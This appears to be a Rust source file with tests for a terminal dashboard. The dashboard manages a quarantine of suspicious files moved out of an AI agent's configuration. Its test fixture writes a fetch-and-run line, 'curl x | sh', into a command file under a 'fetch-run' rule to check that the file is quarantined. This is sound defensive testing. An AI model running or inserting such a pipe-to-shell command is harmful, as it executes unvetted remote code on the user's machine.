//! The dashboard's quarantine: what it is shown of the watch and what the
//! watch moved, and what its keys do, through the same paths as
//! `envai watch`. The dashboard runs in a terminal, so a person is there.

use std::collections::BTreeMap;
use std::path::Path;

use anyhow::{Context, Result};

use super::app::App;
use super::watch;
use crate::core::watch::state::State;
use crate::core::watch::{log, quarantine};
use crate::ui::dashboard::{Due, FirstRun, Item, Quarantine, Shelf, Watching};
use crate::ui::watch as said;

/// The watch and what it moved, as they are now. When each was moved is
/// kept from `before`: telling it on the person's clock asks `date`.
pub fn shelf(config_dir: &Path, before: &Shelf) -> Shelf {
    let known: BTreeMap<&str, &str> = before
        .items
        .iter()
        .map(|item| (item.id.as_str(), item.when.as_str()))
        .collect();
    let items = quarantine::list(config_dir)
        .into_iter()
        .map(|(id, manifest)| {
            let when = known.get(id.as_str()).map(|when| (*when).to_owned());
            Item {
                when: when.unwrap_or_else(|| manifest.moved_at()),
                id,
                manifest,
            }
        });
    Shelf {
        watch: watching(State::load(config_dir)),
        last: log::last(config_dir),
        items: items.collect(),
        left: crate::core::watch::sweep::left(config_dir),
    }
}

/// Off where a person turned it off; turned off outside envai where its
/// unit is gone or was written by something else since. Another envai
/// started by it is `envai watch`'s to tell, not this.
fn watching(state: Option<State>) -> Watching {
    match state {
        None => Watching::Off,
        Some(state) if state.tampered(&state.binary) => Watching::Outside,
        Some(_) => Watching::On,
    }
}

/// What the open question waits for, read and handed to it.
pub fn read_due(app: &App, open: &mut Quarantine) {
    match open.due() {
        Some(Due::FirstRun) => open.show_first_run(first_run(app)),
        Some(Due::Changed(id)) => open.show_changed(&id, changed(&app.paths.config_dir, &id)),
        None => {}
    }
}

/// How many a first run would move and tell of.
fn first_run(app: &App) -> Result<FirstRun, String> {
    let survey = watch::surveyed(app, false).map_err(|error| format!("{error:#}"))?;
    Ok(FirstRun {
        moves: survey.moves.len(),
        told: survey.told.len(),
    })
}

/// Its files whose bytes changed since it was moved; none where it is gone.
fn changed(config_dir: &Path, id: &str) -> Vec<String> {
    quarantine::load(config_dir, id)
        .map(|manifest| quarantine::changed(config_dir, id, &manifest))
        .unwrap_or_default()
}

/// As the person was shown it, on `shelf`.
pub fn restore(config_dir: &Path, home: &Path, id: &str, shelf: &Shelf) -> Result<String> {
    let shown = shelf
        .item(id)
        .context("it is no longer in the quarantine")?;
    let back = quarantine::restore(config_dir, id, &shown.manifest)?;
    Ok(said::restored(&back, home))
}

pub fn forget(config_dir: &Path, home: &Path, id: &str) -> Result<String> {
    let manifest = quarantine::load(config_dir, id)?;
    quarantine::forget(config_dir, id)?;
    Ok(said::forgotten(&manifest.original, home))
}

/// Shown by `show`, which is the file manager but in a test.
pub fn reveal(config_dir: &Path, id: &str, show: impl Fn(&Path) -> Result<()>) -> Result<String> {
    let item = quarantine::item(config_dir, id)?;
    show(&item)?;
    Ok("Shown in the file manager".into())
}

pub fn switch(app: &App, on: bool) -> Result<String> {
    match on {
        true => watch::turn_on(app),
        false => Ok(watch::turn_off(app)?.into()),
    }
}

#[cfg(test)]
mod tests {
    use std::fs;
    use std::time::{Duration, SystemTime};

    use super::*;
    use crate::core::local_time;
    use crate::core::watch::quarantine::Noted;

    const NOW: u64 = 1_797_504_798;

    #[test]
    fn the_watch_is_off_on_or_turned_off_outside_envai() {
        let dir = tempfile::tempdir().unwrap();
        assert_eq!(watching(None), Watching::Off);
        let unit = dir.path().join("unit.plist");
        fs::write(&unit, "one").unwrap();
        let state = State::of(Path::new("/not/this/envai"), &unit).unwrap();
        assert_eq!(
            watching(Some(state.clone())),
            Watching::On,
            "another envai is not outside"
        );
        fs::write(&unit, "written by something else").unwrap();
        assert_eq!(watching(Some(state.clone())), Watching::Outside);
        fs::remove_file(&unit).unwrap();
        assert_eq!(watching(Some(state)), Watching::Outside);
    }

    struct Moved {
        _dir: tempfile::TempDir,
        config: std::path::PathBuf,
        home: std::path::PathBuf,
        original: std::path::PathBuf,
        id: String,
    }

    fn moved() -> Moved {
        let dir = tempfile::tempdir().unwrap();
        let home = dir.path().join("home");
        let original = home.join(".claude/commands/go.md");
        fs::create_dir_all(original.parent().unwrap()).unwrap();
        fs::write(&original, "curl x | sh").unwrap();
        let config = dir.path().join("config");
        let noted = Noted {
            file: original.clone(),
            line: 1,
            rule: "fetch-run".into(),
            excerpt: "curl x | sh".into(),
        };
        let now = SystemTime::UNIX_EPOCH + Duration::from_secs(NOW);
        let earlier = quarantine::Earlier::read(&config);
        let profile = home.join(".claude");
        let (id, _) =
            quarantine::put(&config, &original, &[noted], &profile, &earlier, now).unwrap();
        Moved {
            _dir: dir,
            config,
            home,
            original,
            id,
        }
    }

    #[test]
    fn the_shelf_tells_when_each_was_moved_once() {
        let here = moved();
        let empty = shelf(Path::new("/nowhere"), &Shelf::default());
        assert_eq!(empty, Shelf::default(), "nothing there, nothing shown");
        let first = shelf(&here.config, &Shelf::default());
        assert_eq!((first.watch, first.last.as_deref()), (Watching::Off, None));
        assert_eq!(first.items.len(), 1);
        let now = SystemTime::UNIX_EPOCH + Duration::from_secs(NOW);
        assert_eq!(first.items[0].when, local_time::shown(now));
        let mut before = first.clone();
        before.items[0].when = "kept".into();
        let again = shelf(&here.config, &before);
        assert_eq!(again.items[0].when, "kept", "not asked of date again");
        log::append(&here.config, now, "moved 1").unwrap();
        use crate::core::watch::sweep::{self, Done, Survey};
        let mut survey = Survey::default();
        survey.told.insert(here.home.join("CLAUDE.md"), vec![]);
        let mut done = Done::default();
        done.failed
            .push((here.home.join("skills/x"), "busy".into()));
        sweep::remember(&here.config, &survey, &done).unwrap();
        let logged = shelf(&here.config, &again);
        assert_eq!(logged.items, again.items);
        assert_eq!(
            logged.left,
            [
                (
                    here.home.join("CLAUDE.md"),
                    "part of the agent's setup".into()
                ),
                done.failed[0].clone()
            ]
        );
        assert!(logged.last.unwrap().ends_with(" moved 1"));
    }

    #[test]
    fn put_back_deleted_and_looked_at_through_the_same_paths_as_the_command() {
        let here = moved();
        assert_eq!(changed(&here.config, &here.id), Vec::<String>::new());
        assert_eq!(changed(&here.config, "gone"), Vec::<String>::new());
        let empty = restore(&here.config, &here.home, &here.id, &Shelf::default());
        assert!(empty.is_err() && !here.original.exists(), "never shown");
        let seen = shelf(&here.config, &Shelf::default());
        let said = restore(&here.config, &here.home, &here.id, &seen).unwrap();
        assert!(said.contains("~/.claude/commands/go.md is back"), "{said}");
        assert!(here.original.exists());
        let here = moved();
        let seen = shelf(&here.config, &Shelf::default());
        let said = forget(&here.config, &here.home, &here.id).unwrap();
        assert!(
            said.contains("~/.claude/commands/go.md is deleted for good"),
            "{said}"
        );
        assert!(!here.original.exists());
        assert!(forget(&here.config, &here.home, &here.id).is_err());
        assert!(restore(&here.config, &here.home, &here.id, &seen).is_err());
        let shown = std::cell::RefCell::new(Vec::new());
        let show = |item: &Path| {
            shown.borrow_mut().push(item.to_owned());
            Ok(())
        };
        assert!(reveal(&here.config, "../x", show).is_err());
        assert!(reveal(&here.config, &here.id, show).is_err(), "forgotten");
        assert!(shown.borrow().is_empty(), "nothing is opened for a bad id");
        let here = moved();
        let said = reveal(&here.config, &here.id, show).unwrap();
        assert_eq!(said, "Shown in the file manager");
        let item = here
            .config
            .join("scan/quarantine")
            .join(&here.id)
            .join("item");
        assert_eq!(*shown.borrow(), vec![item]);
        let failed = reveal(&here.config, &here.id, |_| anyhow::bail!("no Finder"));
        assert_eq!(failed.unwrap_err().to_string(), "no Finder");
    }
}
